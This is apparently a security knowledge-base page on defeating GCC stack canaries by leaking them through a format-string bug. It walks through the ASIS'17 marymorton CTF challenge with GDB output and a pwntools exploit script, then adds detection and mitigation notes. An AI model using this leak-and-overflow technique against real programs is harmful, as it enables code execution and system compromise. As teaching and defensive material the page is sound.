# Stack Canary Leak

> Disclosing the per-thread stack canary via an info-leak primitive, then replaying it in an overflow so `__stack_chk_fail` never fires.

## Mechanism

!!! note
    A stack canary (GCC's stack-smashing protector, enabled with `-fstack-protector`,
    `-fstack-protector-strong`, or `-fstack-protector-all`) is a secret word placed
    between local buffers and the saved frame pointer / return address. A linear
    buffer overflow that reaches the return address must overwrite the canary first;
    the function epilogue then detects the change and aborts.

    On x86-64/glibc the master canary lives in Thread-Local Storage at the fixed
    offset `%fs:0x28` — the `stack_guard` field of the `tcbhead_t` thread control
    block. On 32-bit x86 it is at `%gs:0x14`. The compiler emits:

    ```asm
    ; prologue: copy canary from TLS to the stack just below saved RBP
    mov    rax, qword ptr fs:[0x28]
    mov    qword ptr [rbp-0x8], rax
    ...
    ; epilogue: compare stored copy against the live TLS value
    mov    rdx, qword ptr [rbp-0x8]
    xor    rdx, qword ptr fs:[0x28]
    je     .return            ; XOR == 0 means they matched
    call   __stack_chk_fail   ; mismatch -> "*** stack smashing detected ***" + abort
    ```

    The invariant that makes the canary defeatable: the value is **secret but not
    per-call unpredictable**. It is fixed for the lifetime of a thread and — because
    `fork()` does not re-randomize — shared with forked children. The canary's
    least-significant byte is deliberately forced to `0x00`. glibc derives the value
    from `_dl_random` and zeroes the low byte so that string operations (`strcpy`,
    `printf %s`, ...) terminate on it and cannot copy a forged canary through a
    string. A consequence: a leaked 64-bit canary in `%p` output is recognizable
    because it ends in `00` and has 7 random bytes above it.

    Therefore the canary protects only against overflows that **cannot also read
    memory**. If any primitive discloses the on-stack copy — a format-string bug
    (`%p`/`%N$p`), an out-of-bounds read, an uninitialized-memory leak, a `%s`
    overread — the attacker learns the value, then writes it back into the canary
    slot during the overflow. The epilogue XOR yields 0, `__stack_chk_fail` is never
    called, and the saved RBP / return address can be smashed freely.

## Walkthrough

A `printf(user_input)` format-string bug (ASIS'17 *marymorton*, from the Nightmare
collection) lets you read the stack. First, locate the canary's positional offset by
spraying conversion specifiers:

```
%llx.%llx.%llx.%llx.%llx.%llx.%llx.%llx.%llx.%llx.%llx.%llx.%llx.%llx.%llx.%llx.%llx.%llx.%llx.%llx.%llx.%llx.%llx.
```

Cross-check in GDB against `rbp-0x8`, where the prologue stored the canary copy:

```
gef> x/4g $rbp-0x8
0x7fffffffde28: 0x217c6cddb9f90f00
```

The value ending in `00` is the tell-tale glibc canary. Here it surfaced at
positional argument 23. Leak it directly with positional syntax and reuse it:

```python
from pwn import *

target = process('./marymorton')

target.sendline(b"2")
target.sendline(b"%23$llx")          # leak the canary at position 23
target.recvline()
canary = int(target.recvline(), 16)
log.info("canary: " + hex(canary))   # e.g. 0x217c6cddb9f90f00  (low byte 0x00)

# Build the overflow, splicing the correct canary back in:
offset = 0x88                         # buffer -> canary distance
payload  = b"A" * offset
payload += p64(canary)                # canary slot: write its own value back
payload += p64(0xdeadbeef)            # saved RBP filler
payload += rop_chain                  # saved RIP -> ret2system / ret2libc
target.sendline(payload)
```

Expected behavior: the epilogue computes `xor [rbp-0x8], fs:0x28 == 0`, skips
`__stack_chk_fail`, and returns into the ROP chain (e.g. `system("/bin/sh")`)
instead of aborting with `*** stack smashing detected ***`.

## Detection

- A crash log line `*** stack smashing detected ***: terminated` indicates a
  *failed* overflow — the attacker did not know the canary. Repeated such crashes
  from one client are a strong signal of a blind brute-force attempt.
- The leak itself is silent. Detection focuses on the upstream info-leak: anomalous
  format strings in input, oversized reads, or `%p`/`%s` patterns reaching a logging
  or echo path.

## Mitigation

- The canary is **not a standalone mitigation** once an info-leak primitive exists;
  the only real fix is eliminating the disclosure bug (no format-string vulns, no
  OOB/uninitialized reads). See [format-string-canary-leak](format-string-canary-leak.md).
- The forced null low byte and per-thread random value (from `_dl_random`) stop
  forging-via-string-copy.
- Re-randomize on crash: a forking server that `execve`s after `fork` re-rolls both
  the canary and ASLR, breaking byte-by-byte brute force (see [stack-reading](stack-reading.md)
  and [byte-by-byte-canary-brute-force](byte-by-byte-canary-brute-force.md)).
- Enable **Full RELRO** to block `__stack_chk_fail` GOT-entry hijacking.
- In threaded code, a large overflow can clobber the TLS master copy at `%fs:0x28`
  together with the stack copy ([master-tls-canary-overwrite](master-tls-canary-overwrite.md)),
  so both match — guard buffers near thread stacks accordingly.

## References

- [Canary — CTF Wiki](https://ctf-wiki.mahaloz.re/pwn/linux/mitigation/canary/)
- [ASIS'17 marymorton — Nightmare (guyinatuxedo)](https://guyinatuxedo.github.io/14-ret_2_system/asis17_marymorton/index.html)
- [Stack Canaries — HackTricks](https://github.com/HackTricks-wiki/hacktricks/blob/master/src/binary-exploitation/common-binary-protections-and-bypasses/stack-canaries/README.md)
- [Stack Canaries – Gingerly Sidestepping the Cage (SANS Institute)](https://www.sans.org/blog/stack-canaries-gingerly-sidestepping-the-cage)
